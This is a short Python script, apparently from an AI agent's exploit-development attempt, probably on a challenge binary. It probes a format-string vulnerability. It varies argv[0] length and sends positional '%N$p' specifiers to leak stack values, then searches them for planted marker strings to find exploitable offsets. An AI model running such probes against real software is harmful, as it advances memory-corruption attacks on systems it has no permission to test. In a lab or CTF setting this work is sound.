#!/usr/bin/env python3
import re
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner_execve import run_execve

print("=== NONCE:EXECVE-ALIGN-PROBE-168-CODEX-01 ===")
target1 = "0x0000464544434241"
target2 = "0x00004c4b4a494847"
for argv0_len in range(1, 41):
    argv0 = b"Z" * argv0_len
    fmt = b".".join(f"%{i}$p".encode() for i in range(180, 340))
    extras = [b"ABCDEF", b"", b"GHIJKL", b""]
    rc, out, err = run_execve(argv0, [fmt] + extras)
    text = out.decode("latin-1", "replace")
    hits = []
    vals = re.findall(r"0x[0-9a-fA-F]+|\\(nil\\)", text)
    for idx, val in enumerate(vals, start=180):
        if val.lower() in {target1, target2}:
            hits.append((idx, val))
    if hits:
        print(f"argv0_len={argv0_len} hits={hits}")
        print(text[:1000])
        break
else:
    print("no exact aligned marker in searched range")
